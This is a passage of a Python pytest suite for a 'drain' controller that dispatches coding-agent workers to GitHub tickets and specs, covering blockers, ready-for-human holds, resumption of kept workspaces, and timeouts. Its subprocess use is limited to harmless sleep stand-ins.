    # ticket 2 is claimed by another worker while drain builds ticket 1
    r = sb.drain("--once", env={"TAKE_AFTER_BUILD": "2"})
    assert "passed over: #2 claimed (in-progress)" in r.stdout.splitlines()
    assert "ready, not started" not in r.stdout


def test_a_resumed_anchor_under_once_still_reads_the_queue_to_say_what_it_passed_over(
    sb,
):
    sb.write_state(
        {1: {"labels": ["in-progress"]}, 2: {}},
        comments=[["1", "drain anchor: implement-1"]],
    )
    sb.git(
        sb.repo,
        "worktree",
        "add",
        "-q",
        "--no-track",
        "-b",
        "implement-1",
        sb.worktree(1),
        "origin/main",
    )
    r = sb.drain("--once", env={"HERDR_GONE": "1"})
    assert "not read" not in r.stdout
    assert "passed over: #2 ready, not started (--once reached)" in r.stdout


def test_an_anchor_refusal_does_not_claim_the_queue_was_never_read(sb):
    sb.write_state({1: {}})
    r = sb.drain("--anchor", "5")
    assert r.returncode == 1
    assert "not read (no queue read" not in r.stdout
    assert "ended: stopped" in r.stdout


def test_a_non_empty_queue_never_waits_out_the_retry(sb):
    import time

    sb.write_state({1: {}})
    started = time.monotonic()
    r = sb.drain("--once", env={"DRAIN_FRONTIER_RETRY_SECONDS": "60"})
    assert r.returncode == 0, r.stderr
    assert time.monotonic() - started < 30


def test_a_queue_of_one_spec_and_its_slices_is_dispatched_as_a_spec_run_and_merged(sb):
    sb.spec_state()
    r = sb.drain("--once", env={"SPEC_SLICES": "2 3"})
    assert r.returncode == 0, r.stderr
    assert [c["argv"] for c in sb.dispatch_runs()] == [
        ["--repo", sb.repo, "--controller", "drain", "--spec", "1"]
    ]
    assert sb.chooser_runs() == [], "a spec's slices are its own bundle: no chooser"
    st = sb.state()
    assert [i["state"] for i in st["issues"].values()] == ["closed"] * 3
    assert ["1", "drain anchor: spec-1"] in st["comments"]
    assert "spec-1" in read(sb.cleanup_log)
    assert ["agent", "get", "repo-spec-1"] in sb.herdr_calls()
    assert "bundle started: #1 ticket 1  pane repo-spec-1" in r.stdout
    assert "merged:\n  #1 #2 #3  https://example.test/pull/101" in r.stdout


def test_the_lowest_numbered_unit_goes_first_whether_a_ticket_or_a_spec(sb):
    sb.write_state({1: {}, 2: SPEC, 3: {"parent": 2}, 4: {"parent": 2}, 5: {}})
    r = sb.drain(env={"SPEC_SLICES": "3 4"})
    assert r.returncode == 0, r.stderr
    runs = sb.dispatch_runs()
    assert [c["n"] for c in runs] == ["1", "2", "5"]
    assert ["--spec" in c["argv"] for c in runs] == [False, True, False]
    prompt = sb.chooser_runs()[0]["prompt"]
    assert "#2 " not in prompt
    assert "#3 " not in prompt


def test_a_spec_without_the_ready_label_is_not_dispatched(sb):
    # `implement-dispatch --spec` refuses a spec that is not `ready-for-agent`.
    sb.write_state({1: {"labels": ["spec"]}, 2: {"parent": 1}, 3: {"parent": 1}})
    r = sb.drain()
    assert "nothing to drain" in r.stdout
    assert "waiting: ready slices of spec #1, which drain cannot start" in r.stdout
    assert sb.dispatch_runs() == []


def test_a_slice_of_a_closed_spec_is_named_not_left_behind(sb):
    # The slice reads `stranded`, and drain says so beside `waiting:`.
    sb.write_state({1: {**SPEC, "state": "closed"}, 2: {"parent": 1}})
    r = sb.drain()
    assert "nothing to drain" in r.stdout
    assert "stranded: #2" in r.stdout
    assert "closed" in r.stdout
    assert sb.dispatch_runs() == []


def test_a_stranded_slice_is_named_even_when_another_ticket_is_started(sb):
    sb.write_state({1: {**SPEC, "state": "closed"}, 2: {"parent": 1}, 3: {}})
    r = sb.drain("--once")
    assert "stranded: #2" in r.stdout
    assert r.stdout.count("stranded: #2") == 1


def test_a_blocked_spec_is_not_dispatched(sb):
    sb.write_state(
        {
            1: {**SPEC, "body": "## Blocked by\n\n- #9\n"},
            2: {"parent": 1},
            9: {"labels": []},
        }
    )
    r = sb.drain()
    assert "nothing to drain" in r.stdout
    assert sb.dispatch_runs() == []


def test_a_spec_whose_only_slice_is_blocked_is_passed_over_not_anchored(sb):
    sb.write_state(
        {
            1: SPEC,
            2: {"parent": 1, "body": "## Blocked by\n\n- #9\n"},
            9: {"labels": []},
        }
    )
    r = sb.drain()
    assert sb.dispatch_runs() == []
    assert (
        "passed over: #1 spec with no dispatchable slice: #2 blocked by #9" in r.stdout
    )
    assert "drain anchor: spec-1" not in [b for _, b in sb.state()["comments"]]


def _cross_spec_state(sb, upstream, landed=True):
    """Spec #10 has a clear slice #11 and a slice #12 blocked by #21, a slice of spec #20 that is
    merged into `spec-20` (its PR body says `Closes #21`) and still open (#2166)."""
    sb.write_state(
        {
            10: SPEC,
            11: {"parent": 10},
            12: {"parent": 10, "body": "## Blocked by\n\n- #21\n"},
            20: upstream,
            21: {"parent": 20, "labels": ["in-progress"]},
            22: {"parent": 20},
        }
    )
    st = sb.state()
    st["merged_prs"] = {"spec-20": ["x\n\nCloses #21\n"] if landed else []}
    sb.save(st)


def test_a_spec_waiting_on_another_specs_unlanded_branch_anchors_the_blocking_spec_first_2166(
    sb,
):
    _cross_spec_state(sb, SPEC)
    sb.drain("--once")
    assert [c["argv"][-1] for c in sb.dispatch_runs()] == ["20"]


def test_a_spec_blocked_by_an_open_slice_that_is_not_landed_anywhere_still_anchors_2166(
    sb,
):
    _cross_spec_state(sb, SPEC, landed=False)
    sb.drain("--once")
    assert [c["argv"][-1] for c in sb.dispatch_runs()] == ["10"]


def test_a_spec_whose_blocking_spec_cannot_start_is_passed_over_naming_it_2166(sb):
    _cross_spec_state(sb, {"labels": ["spec"]})
    r = sb.drain()
    assert sb.dispatch_runs() == []
    assert any(
        l.startswith("passed over: #10 ") and "#20" in l and "spec-20" in l
        for l in r.stdout.splitlines()
    ), r.stdout
    assert "waiting: ready slices of spec #10" not in r.stdout


def test_anchor_naming_a_spec_held_by_another_specs_branch_is_refused_2166(sb):
    _cross_spec_state(sb, {"labels": ["spec"]})
    r = sb.drain("--anchor", "10", "--once")
    assert "--anchor #10 is passed over:" in r.stdout + r.stderr
    assert sb.dispatch_runs() == []


def test_a_native_blocker_landed_on_the_slices_own_spec_branch_is_not_an_upstream_spec_2166(
    d,
):
    issues = [
        mem_issue(1, ["spec"]),
        mem_issue(2, [], parent=1),
        mem_issue(3, [], parent=1, blockers=[2]),
    ]
    ctx = _barren_ctx(issues)
    ctx.tracker._merged = {"spec-1": ["Closes #2"]}
    buckets = {"blocked": [{"number": 3, "blockers": [], "why": "native dependencies"}]}
    assert d.upstream_specs(ctx, {i["number"]: i for i in issues}, buckets, {1}) == (
        {},
        {},
    )


def _upstream_issues():
    return [
        mem_issue(1, ["spec"]),
        mem_issue(2, [], parent=1, blockers=[3]),
        mem_issue(3, [], parent=4),
        mem_issue(4, ["spec"]),
    ]


_UPSTREAM_BUCKETS = {
    "blocked": [{"number": 2, "blockers": [], "why": "native dependencies"}]
}


def test_a_native_blocker_landed_on_another_specs_branch_is_an_upstream_spec_2166(d):
    ctx = _barren_ctx(_upstream_issues())
    ctx.tracker._merged = {"spec-4": ["Closes #3"]}
    by_number = {i["number"]: i for i in _upstream_issues()}
    got = d.upstream_specs(ctx, by_number, _UPSTREAM_BUCKETS, {1})
    assert got == ({1: {4: [2]}}, {})


@pytest.mark.parametrize("op", ["native_blockers:2", "merged_bodies:spec-4", "issue"])
def test_an_unreadable_blocker_holds_that_spec_instead_of_anchoring_it_2166(d, op):
    ctx = _barren_ctx(_upstream_issues(), broken={op: "boom"})
    ctx.tracker._merged = {"spec-4": ["Closes #3"]}
    by_number = {i["number"]: i for i in _upstream_issues()}
    out, failed = d.upstream_specs(ctx, by_number, _UPSTREAM_BUCKETS, {1})
    assert out == {} and "boom" in failed[1] and "#2" in failed[1]


def test_a_blocked_ticket_whose_parent_is_malformed_does_not_hold_the_specs_2166(d):
    issues = _upstream_issues()
    issues[1] = mem_issue(2, [], blockers=[3], body="Part of other/repo#12\n")
    ctx = _barren_ctx(issues)
    by_number = {i["number"]: i for i in issues}
    assert d.upstream_specs(ctx, by_number, _UPSTREAM_BUCKETS, {1}) == ({}, {})


def test_an_upstream_spec_with_a_kept_workspace_does_not_let_the_spec_anchor_2166(sb):
    _cross_spec_state(sb, SPEC)
    Path(sb.repo, ".claude", "worktrees", "spec-20").mkdir(parents=True)
    r = sb.drain()
    assert sb.dispatch_runs() == []
    assert any(
        l.startswith("passed over: #10 ") and "workspace is kept" in l
        for l in r.stdout.splitlines()
    ), r.stdout


def test_a_spec_with_no_slice_at_all_is_passed_over_and_the_drain_goes_on(sb):
    sb.write_state({1: SPEC, 3: {}})
    r = sb.drain("--once")
    assert r.returncode == 0, r.stderr
    assert (
        "passed over: #1 spec with no dispatchable slice (it has no ready slice)"
        in r.stdout
    )
    assert [c["argv"][-1] for c in sb.dispatch_runs()] == ["3"], (
        "the ticket behind it still runs"
    )


def test_a_spec_with_one_unblocked_slice_beside_a_blocked_one_is_anchored(sb):
    sb.write_state(
        {
            1: SPEC,
            2: {"parent": 1},
            3: {"parent": 1, "body": "## Blocked by\n\n- #9\n"},
            9: {"labels": []},
        }
    )
    sb.drain("--once")
    assert [c["argv"] for c in sb.dispatch_runs()] == [
        ["--repo", sb.repo, "--controller", "drain", "--spec", "1"]
    ]


HUMAN_SLICE = {
    "parent": 1,
    "labels": ["ready-for-human"],
}  # no ready-for-agent: the shape to-tickets gives it


def test_a_spec_with_a_ready_for_human_slice_is_passed_over_not_anchored_and_the_drain_goes_on(
    sb,
):
    sb.write_state({1: SPEC, 2: {"parent": 1}, 3: HUMAN_SLICE, 4: {}})
    r = sb.drain("--once")
    assert r.returncode == 0, r.stderr
    assert "passed over: #1 slice #3 is ready-for-human" in r.stdout.splitlines()
    assert [c["argv"][-1] for c in sb.dispatch_runs()] == ["4"], (
        "the ticket behind it still runs"
    )
    assert "drain anchor: spec-1" not in [b for _, b in sb.state()["comments"]]


def test_a_spec_names_every_ready_for_human_slice(sb):
    sb.write_state({1: SPEC, 2: {**HUMAN_SLICE}, 3: {**HUMAN_SLICE}})
    r = sb.drain()
    assert "passed over: #1 slices #2, #3 are ready-for-human" in r.stdout.splitlines()
    assert sb.dispatch_runs() == []


def test_a_blocked_ready_for_human_slice_still_holds_its_spec_and_the_spec_is_not_waiting(
    sb,
):
    sb.write_state(
        {
            1: SPEC,
            2: {"parent": 1},
            3: {**HUMAN_SLICE, "body": "## Blocked by\n\n- #2\n"},
        }
    )
    r = sb.drain()
    assert "passed over: #1 slice #3 is ready-for-human" in r.stdout.splitlines()
    assert "waiting:" not in r.stdout
    assert sb.dispatch_runs() == []


def test_a_ready_for_human_slice_that_cannot_be_read_stops_the_drain_not_anchors_the_spec(
    d,
):
    ctx = _barren_ctx(
        [mem_issue(1, ["spec"]), mem_issue(2, ["ready-for-human"], parent=1)],
        broken={"parent_link:2": "boom"},
    )
    with pytest.raises(d.DrainError, match=r"ready-for-human slices: .*boom"):
        d.human_held_specs(ctx, {1})


def test_anchor_naming_a_spec_with_a_ready_for_human_slice_is_refused(sb):
    sb.write_state({1: SPEC, 2: HUMAN_SLICE})
    r = sb.drain("--anchor", "1", "--once")
    assert "--anchor #1 is passed over: slice #2 is ready-for-human" in (
        r.stdout + r.stderr
    )
    assert sb.dispatch_runs() == []


NEEDS_INFO_SLICE = {"parent": 1, "labels": ["needs-info"]}


def test_a_spec_whose_one_open_slice_is_needs_info_is_passed_over_and_not_dispatched(
    sb,
):
    sb.write_state({1: SPEC, 3: NEEDS_INFO_SLICE})
    r = sb.drain()
    assert "passed over: #1 slice #3 is needs-info" in r.stdout.splitlines()
    assert sb.dispatch_runs() == []


def test_the_same_spec_with_that_slice_ready_for_agent_is_dispatched(sb):
    sb.write_state({1: SPEC, 3: {**NEEDS_INFO_SLICE, "labels": ["ready-for-agent"]}})
    sb.drain("--once")
    assert [c["argv"] for c in sb.dispatch_runs()] == [
        ["--repo", sb.repo, "--controller", "drain", "--spec", "1"]
    ]


def test_a_needs_info_slice_holds_its_spec_beside_a_ready_one(sb):
    sb.write_state({1: SPEC, 2: {"parent": 1}, 3: NEEDS_INFO_SLICE, 4: {}})
    r = sb.drain("--once")
    assert "passed over: #1 slice #3 is needs-info" in r.stdout.splitlines()
    assert [c["argv"][-1] for c in sb.dispatch_runs()] == ["4"]


def test_a_spec_held_by_both_labels_names_each(d):
    ctx = _barren_ctx(
        [
            mem_issue(1, ["spec"]),
            mem_issue(2, ["ready-for-human"], parent=1),
            # newest first, as GitHub lists them
            mem_issue(4, ["needs-info"], parent=1),
            mem_issue(3, ["needs-info"], parent=1),
        ]
    )
    assert d.human_held_specs(ctx, {1}) == {
        1: "slice #2 is ready-for-human; slices #3, #4 are needs-info"
    }


def test_a_needs_info_slice_that_cannot_be_read_stops_the_drain(d):
    ctx = _barren_ctx(
        [mem_issue(1, ["spec"]), mem_issue(2, ["needs-info"], parent=1)],
        broken={"parent_link:2": "boom"},
    )
    with pytest.raises(d.DrainError, match=r"needs-info slices: .*boom"):
        d.human_held_specs(ctx, {1})


def test_a_ready_for_human_issue_with_an_unreadable_parent_line_still_stops_the_drain(
    d,
):
    ctx = _barren_ctx(
        [
            mem_issue(1, ["spec"]),
            mem_issue(2, ["ready-for-human"], body="## Parent\n\nthe big one\n"),
        ]
    )
    with pytest.raises(d.DrainError, match=r"ready-for-human slices: .*the big one"):
        d.human_held_specs(ctx, {1})


def test_an_unrelated_needs_info_draft_with_an_unreadable_parent_line_holds_nothing(d):
    ctx = _barren_ctx(
        [
            mem_issue(1, ["spec"]),
            mem_issue(2, ["needs-info"], body="## Parent\n\nthe big one\n"),
            mem_issue(3, ["needs-info"], parent=1),
        ]
    )
    assert d.human_held_specs(ctx, {1}) == {1: "slice #3 is needs-info"}


def test_a_spec_pr_may_close_more_tickets_than_bundle_max_when_all_are_its_slices(sb):
    sb.spec_state(slices=(2, 3, 4, 5))
    r = sb.drain("--once", "--bundle-max", "2", env={"SPEC_SLICES": "2 3 4 5"})
    assert r.returncode == 0, r.stderr
    assert sb.state()["merged"][0][0] == [1, 2, 3, 4, 5]


def test_a_spec_pr_that_closes_a_ticket_that_is_not_its_slice_is_a_failed_build(sb):
    sb.spec_state(slices=(2,), extra={9: {}})
    r = sb.drain("--once", env={"SPEC_SLICES": "2", "EXTRA_CLOSE": "9"})
    assert r.returncode == 0, r.stderr
    assert "closes #9 which is not a slice of spec #1" in sb.handed_comment(1)[0]
    assert "merged" not in sb.state()


def test_a_spec_pr_that_does_not_close_the_spec_is_a_failed_build(sb):
    sb.spec_state()
    sb.drain("--once", env={"SPEC_SLICES": "2 3", "NO_ANCHOR": "1"})
    assert "does not close the anchor #1" in sb.handed_comment(1)[0]


def test_a_spec_run_that_fails_hands_the_spec_and_its_claimed_slices_over_and_closes_every_pane(
    sb,
):
    # Ticket 8 is another run's claim; 9's parent line names another repo, so its parent cannot be read.
    sb.spec_state(
        extra={
            8: {"labels": ["in-progress"]},
            9: {"labels": ["in-progress"], "body": "Part of other/repo#12\n"},
        }
    )
    sb.drain("--once", env={"SPEC_SLICES": "2 3", "FAIL_TICKETS": "1"})
    for n in (8, 9):
        assert sb.labels(n) == ["in-progress"], "not this spec's: left alone"
        assert ["agent", "get", f"repo-{n}"] not in sb.herdr_calls()
    for n in (1, 2, 3):
        assert "ready-for-human" in sb.labels(n)
        assert "in-progress" not in sb.labels(n)
        assert len(sb.handed_comment(n)) == 1
    assert "The worktree spec-1 is kept" in sb.handed_comment(1)[0]
    closes = [c for c in sb.herdr_calls() if c[:2] == ["pane", "close"]]
    assert len(closes) == 3, "the spec run's pane and each slice worker's"
    assert ["agent", "get", "repo-3"] in sb.herdr_calls()


def test_a_one_slice_spec_whose_run_lands_it_without_an_integration_pr_is_reported_landed(
    sb,
):
    sb.spec_state(slices=(2,))
    r = sb.drain("--once", env={"SPEC_SLICES": "2", "LIGHT": "1"})
    assert r.returncode == 0, r.stderr
    assert "#1  (landed on main, no PR)" in r.stdout
    assert "spec-1" in read(sb.cleanup_log)


def test_an_anchor_note_that_names_another_ticket_or_is_malformed_is_not_resumed(sb):
    for note in (
        "drain anchor: spec-2",
        "drain anchor: implement-1 extra",
        "drain anchor: whatever",
    ):
        sb.write_state({1: {"labels": ["in-progress"]}}, comments=[["1", note]])
        sb.drain("--once", env={"HERDR_GONE": "1"})
        assert sb.dispatch_runs() == [], note
        assert sb.handed_comment(1) == [], note


def test_a_spec_whose_workspace_is_kept_is_not_picked_again(sb):
    sb.spec_state()
    Path(sb.repo, ".claude", "worktrees", "spec-1").mkdir(parents=True)
    r = sb.drain()
    assert "nothing to drain" in r.stdout


def keep_spec_workspace(sb, n=1):
    """The `spec-<n>` workspace a drain that stopped mid-spec leaves: its branch checked out
    under `.claude/worktrees`, its pane gone (`HERDR_GONE`)."""
    sb.git(
        sb.repo,
        "worktree",
        "add",
        "-q",
        "-b",
        f"spec-{n}",
        str(Path(sb.repo, ".claude", "worktrees", f"spec-{n}")),
        "origin/main",
    )


def test_a_rerun_resumes_a_spec_in_its_kept_workspace_and_reaches_its_pr_2131(sb):
    sb.write_state(
        {
            1: {**SPEC, "labels": ["spec", "in-progress"]},
            2: {"parent": 1, "labels": ["in-progress"]},
        },
        comments=[["1", "drain anchor: spec-1"]],
    )
    keep_spec_workspace(sb)
    r = sb.drain("--once", env={"HERDR_GONE": "1", "SPEC_SLICES": "2"})
    assert r.returncode == 0, r.stdout + r.stderr
    runs = sb.dispatch_runs()
    assert [c["n"] for c in runs] == ["1"]
    assert "--resume" in runs[0]["argv"], runs
    assert "resuming: #1 spec run restarted in its kept workspace" in r.stdout
    assert sb.handed_comment(1) == [], "a restart is no handoff"
    assert "handed to Chris" not in r.stdout
    assert "merged" in r.stdout


def test_a_spec_whose_restart_is_refused_stops_the_drain_and_stays_resumable_2131(sb):
    sb.write_state(
        {
            1: {**SPEC, "labels": ["spec", "in-progress"]},
            2: {"parent": 1, "labels": ["in-progress"]},
        },
        comments=[["1", "drain anchor: spec-1"]],
    )
    keep_spec_workspace(sb)
    r = sb.drain("--once", env={"HERDR_GONE": "1", "RESUME_REFUSE": "1"})
    assert r.returncode == 1
    assert "stopped: implement-dispatch --resume failed" in r.stdout
    assert sb.handed_comment(1) == [], "the environment's failure is no handoff"
    assert "ready-for-human" not in sb.labels(1)
    assert sb.labels(1) == ["spec", "in-progress"]


def test_a_spec_whose_pr_look_fails_stops_the_drain_and_is_never_handed_over_2131(sb):
    sb.write_state(
        {
            1: {**SPEC, "labels": ["spec", "in-progress"]},
            2: {"parent": 1, "labels": ["in-progress"]},
        },
        comments=[["1", "drain anchor: spec-1"]],
    )
    keep_spec_workspace(sb)
    r = sb.drain("--once", env={"HERDR_GONE": "1", "FAIL_PR_LIST": "1"})
    assert r.returncode == 1
    assert "stopped:" in r.stdout
    assert sb.dispatch_runs() == []
    assert sb.handed_comment(1) == []
    assert sb.labels(1) == ["spec", "in-progress"]


def test_a_spec_with_an_open_pr_and_no_pane_is_not_restarted_2131(sb):
    pr = {
        "number": 101,
        "url": "https://example.test/pull/101",
        "head": "0" * 40,
        "closes": [1, 2],
        "draft": False,
        "status": "CLEAN",
    }
    sb.write_state(
        {
            1: {**SPEC, "labels": ["spec", "in-progress"]},
            2: {"parent": 1, "labels": ["in-progress"]},
        },
        prs={"spec-1": pr},
        comments=[["1", "drain anchor: spec-1"]],
    )
    keep_spec_workspace(sb)
    r = sb.drain("--once", env={"HERDR_GONE": "1"})
    assert sb.dispatch_runs() == []
    assert "resuming:" not in r.stdout


def test_a_restart_whose_github_read_failed_passes_the_spec_over_and_keeps_it_resumable_2133(
    sb,
):
    sb.write_state(
        {
            1: {**SPEC, "labels": ["spec", "in-progress"]},
            2: {"parent": 1, "labels": ["in-progress"]},
        },
        comments=[["1", "drain anchor: spec-1"]],
    )
    keep_spec_workspace(sb)
    r = sb.drain(env={"HERDR_GONE": "1", "READ_FAIL_TICKETS": "1"})
    assert r.returncode == 0, r.stdout + r.stderr
    assert "passed over: #1" in r.stdout
    assert "stopped:" not in r.stdout
    assert [c["n"] for c in sb.dispatch_runs()] == ["1"], "tried once, not in a loop"
    assert sb.handed_comment(1) == []
    assert sb.labels(1) == ["spec", "in-progress"]


def test_a_spec_with_no_kept_workspace_and_no_pane_is_still_handed_over_2131(sb):
    sb.write_state(
        {
            1: {**SPEC, "labels": ["spec", "in-progress"]},
            2: {"parent": 1, "labels": ["in-progress"]},
        },
        comments=[["1", "drain anchor: spec-1"]],
    )
    sb.drain("--once", env={"HERDR_GONE": "1"})
    assert sb.dispatch_runs() == []
    assert "the worker repo-spec-1 is gone" in sb.handed_comment(1)[0]


def test_a_spec_the_run_did_not_start_is_never_taken(sb):
    # A session's spec run: in-progress, no `drain anchor:` comment, and its
    # slices still read `slice` on the frontier.
    sb.write_state({1: {**SPEC, "labels": ["spec", "in-progress"]}, 2: {"parent": 1}})
    r = sb.drain()
    assert "nothing to drain" in r.stdout
    assert sb.dispatch_runs() == []


def test_anchor_may_name_a_spec(sb):
    sb.write_state({1: {}, 2: SPEC, 3: {"parent": 2}})
    r = sb.drain("--anchor", "2", "--once", env={"SPEC_SLICES": "3"})
    assert r.returncode == 0, r.stderr
    assert [c["n"] for c in sb.dispatch_runs()] == ["2"]
    assert sb.labels(1) == ["ready-for-agent"]


# `wait_for_worker`'s wall clock, in-process: a three-hour clock has no
# command-line witness.


@pytest.fixture
def d(monkeypatch, tmp_path):
    """The drain module with every wait knob shortened for one test; monkeypatch restores them.
    `JOBS_DIR` is an empty directory, so no test reads this machine's live `job-run` jobs."""
    import drain

    monkeypatch.setattr(drain, "POLL_SECONDS", 0.05)
    empty = tmp_path / "no-jobs"
    empty.mkdir()
    monkeypatch.setattr(drain, "JOBS_DIR", str(empty))
    return drain


@pytest.fixture
def ctx():
    import tracker

    return type(
        "Ctx",
        (),
        {
            "repo": "o/r",
            "root": "/x/repo",
            "tracker": tracker.MemoryTracker([mem_issue(1, [])]),
        },
    )()


def test_a_worker_that_never_goes_idle_fails_at_the_wall_clock(d, monkeypatch):
    monkeypatch.setattr(d, "WALL_CLOCK_SECONDS", 0.3)
    monkeypatch.setattr(d, "agent_status", lambda name: "working")
    with pytest.raises(d.DrainError) as caught:
        d.wait_for_worker(None, "implement-1", "repo-1", [1])
    assert "passed the 0.3s wall clock" in str(caught.value)


class SteppedClock:
    """A stand-in for drain's `time`: `sleep` advances one tick, whatever it is asked."""

    def __init__(self):
        self.tick = 0

    def monotonic(self):
        return self.tick

    def sleep(self, _seconds):
        self.tick += 1


def test_a_spec_run_idle_while_its_slice_workers_work_is_not_a_failed_build(
    d, ctx, monkeypatch
):
    # A stepped clock: one tick per poll, so no real time decides the outcome. Slices work for
    # ticks 0-5, the grace (3) starts at tick 6 and would end at 9, the PR appears at tick 8.
    # With no slice-work reset the grace would have ended at tick 3.
    clock = SteppedClock()
    monkeypatch.setattr(d, "time", clock)
    monkeypatch.setattr(d, "IDLE_GRACE_SECONDS", 3)
    monkeypatch.setattr(d, "agent_status", lambda name: "idle")
    monkeypatch.setattr(d, "slices_working", lambda ctx, spec: clock.tick < 6)
    monkeypatch.setattr(
        d, "open_pr", lambda ctx, branch: {"number": 1} if clock.tick >= 8 else None
    )
    assert d.wait_for_worker(ctx, "spec-1", "repo-spec-1", [1], spec=1) == "pr"


@pytest.mark.parametrize(
    "statuses, expected",
    [
        ({"repo-2": "idle", "repo-3": "working"}, True),
        ({"repo-2": "idle", "repo-3": "blocked"}, False),
        ({"repo-2": "done", "repo-3": None}, False),
    ],
)
def test_a_slice_worker_counts_as_working_only_while_it_is_working(
    d, ctx, monkeypatch, statuses, expected
):
    monkeypatch.setattr(d, "claimed_slices", lambda ctx, spec: [2, 3])
    monkeypatch.setattr(d, "agent_status", statuses.get)
    assert d.slices_working(ctx, 1) is expected, statuses


def test_a_slice_idle_beside_its_own_live_job_counts_as_working_2227(
    d, ctx, monkeypatch
):
    monkeypatch.setattr(d, "claimed_slices", lambda ctx, spec: [2, 3])
    monkeypatch.setattr(d, "agent_status", lambda name: "idle")
    live = {d.workspace_path(ctx, 3, d.TICKET): "ci-rerun-3"}
    monkeypatch.setattr(d, "live_job", lambda ws: live.get(ws))
    assert d.slices_working(ctx, 1) is True
    live.clear()
    assert d.slices_working(ctx, 1) is False


def test_a_blocked_slice_is_not_held_by_a_live_job_2227(d, ctx, monkeypatch):
    monkeypatch.setattr(d, "claimed_slices", lambda ctx, spec: [2])
    monkeypatch.setattr(d, "agent_status", lambda name: "blocked")
    monkeypatch.setattr(d, "live_job", lambda ws: "j")
    assert d.slices_working(ctx, 1) is False


def _job(jobs, name, pid, ended=False):
    """A `job-run` run directory: `pid`, and `exit` once it has ended. The wrapper's cwd is its
    process's, which is what `live_job` reads."""
    run = jobs / name
    run.mkdir(parents=True)
    (run / "pid").write_text(f"{pid}\n")
    if ended:
        (run / "exit").write_text("rc=1\ncause=exit\nended=x\n")


@pytest.fixture
def jobs(d):
    """The empty job-run cache `d` points `JOBS_DIR` at."""
    return pathlib.Path(d.JOBS_DIR)


@contextlib.contextmanager
def wrapper(cwd, name="job-run"):
    """A live process standing in for a job's wrapper: `name` in its command line (a copy of
    `sleep` named so), running in `cwd`."""
    cwd.mkdir(exist_ok=True)
    exe = cwd.parent / name
    shutil.copy("/bin/sleep", exe)
    proc = subprocess.Popen([str(exe), "30"], cwd=cwd)
    try:
        yield proc.pid
    finally:
        proc.kill()
        proc.wait()


@pytest.mark.parametrize("sub", ["", "sub/deeper"])
def test_a_live_job_in_the_workspace_or_below_it_is_found(d, jobs, tmp_path, sub):
    ws = tmp_path / "ws"
    cwd = ws / sub if sub else ws
    cwd.mkdir(parents=True)
    with wrapper(cwd) as pid:
        _job(jobs, "sweep-725", pid)
        assert d.live_job(str(ws)) == "sweep-725"


@pytest.mark.parametrize(
    "case",
    ["ended", "other-dir", "sibling-prefix", "dead-pid", "no-pid", "not-a-wrapper"],
)
def test_a_job_that_is_not_live_in_the_workspace_is_not_found(d, jobs, tmp_path, case):
    ws = tmp_path / "ws"
    ws.mkdir()
    cwd = {"other-dir": tmp_path / "other", "sibling-prefix": tmp_path / "ws0"}.get(
        case, ws
    )
    with wrapper(cwd, name="sleep" if case == "not-a-wrapper" else "job-run") as pid:
        if case == "no-pid":
            (jobs / "j").mkdir()
        else:
            _job(
                jobs,
                "j",
                2**22 + 12345 if case == "dead-pid" else pid,
                ended=case == "ended",
            )
        assert d.live_job(str(ws)) is None, case


@contextlib.contextmanager
def session(tmp_path, ws, body):
    """A live process standing in for a worker's `claude` session, running in `ws` and running
    the script `body`. The script is a file, so the session's own command line never carries the
    marker a harness shell's does. Yields once the script has touched `ready`."""
    ws.mkdir(parents=True, exist_ok=True)
    script, ready = tmp_path / "session.sh", tmp_path / "ready"
    script.write_text(body.replace("READY", str(ready)) + "\nwait\n")
    proc = subprocess.Popen(["bash", str(script)], cwd=ws, start_new_session=True)
    try:
        for _ in range(500):
            if ready.exists():
                break
            time.sleep(0.01)
        assert ready.exists(), "the stand-in session never started its shell"
        yield
    finally:
        os.killpg(proc.pid, signal.SIGKILL)
        proc.wait()


# How the harness starts a Bash tool shell: its snapshot is in the command line. The trailing
# `:` keeps bash from exec'ing `sleep` over itself.
SNAPSHOT = "/h/.claude/shell-snapshots/snapshot-bash-1.sh"
SHELL = f"bash -c 'touch READY; sleep 30; :' {SNAPSHOT} &"


@pytest.mark.parametrize("move", ["", "cd / && "])
def test_a_workers_background_shell_is_found_wherever_it_has_cd_ed_2350(
    d, tmp_path, move
):
    ws = tmp_path / "ws"
    with session(tmp_path, ws, SHELL.replace("touch", move + "touch")):
        assert d.live_shell(str(ws)) is True


@pytest.mark.parametrize("case", ["other-workspace", "not-a-harness-shell", "too-old"])
def test_a_process_that_is_not_live_shell_work_is_not_found_2350(
    d, tmp_path, monkeypatch, case
):
    ws = tmp_path / "ws"
    body = SHELL
    if case == "not-a-harness-shell":
        body = "bash -c 'touch READY; sleep 30; :' &"
    if case == "too-old":
        monkeypatch.setattr(d, "BACKGROUND_SHELL_SECONDS", -1)
    with session(tmp_path, ws, body):
        asked = tmp_path / "ws0" if case == "other-workspace" else ws
        asked.mkdir(exist_ok=True)
        assert d.live_shell(str(asked)) is False, case


def test_a_young_subshell_does_not_keep_a_hung_shell_alive_2350(
    d, tmp_path, monkeypatch
):
    monkeypatch.setattr(d, "BACKGROUND_SHELL_SECONDS", 1)
    ws = tmp_path / "ws"
    body = f"bash -c 'sleep 1.5; (touch READY; sleep 30; :); :' {SNAPSHOT} &"
    with session(tmp_path, ws, body):
        assert d.live_shell(str(ws)) is False


def test_an_idle_worker_beside_a_background_shell_is_not_resumed_until_it_ends_2350(
    d, ctx, monkeypatch
):
    rig = ResumeRig(d, ctx, monkeypatch, pr_at=8)
    monkeypatch.setattr(
        d, "live_shell", lambda ws, own_cwd=False: 4242 if rig.clock.tick < 6 else None
    )
    assert d.wait_for_worker(ctx, "implement-1", "repo-1", [1]) == "pr"
    assert rig.prompts == []


def test_a_slice_idle_beside_its_background_shell_counts_as_working_2350(
    d, ctx, monkeypatch
):
    monkeypatch.setattr(d, "claimed_slices", lambda ctx, spec: [2, 3])
    monkeypatch.setattr(d, "agent_status", lambda name: "idle")
    live = {d.workspace_path(ctx, 3, d.TICKET): 4242}
    monkeypatch.setattr(d, "live_shell", lambda ws, own_cwd=False: live.get(ws))
    assert d.slices_working(ctx, 1) is True
    live.clear()
    assert d.slices_working(ctx, 1) is False


def test_the_wait_asks_for_the_jobs_of_the_workers_own_workspace(d, ctx, monkeypatch):
    asked = []
    monkeypatch.setattr(d, "WALL_CLOCK_SECONDS", 0.2)
    monkeypatch.setattr(d, "agent_status", lambda name: "idle")
    monkeypatch.setattr(d, "live_job", lambda ws: asked.append(ws) or "j")
    monkeypatch.setattr(d, "open_pr", lambda ctx, branch: None)
    with pytest.raises(d.DrainError):
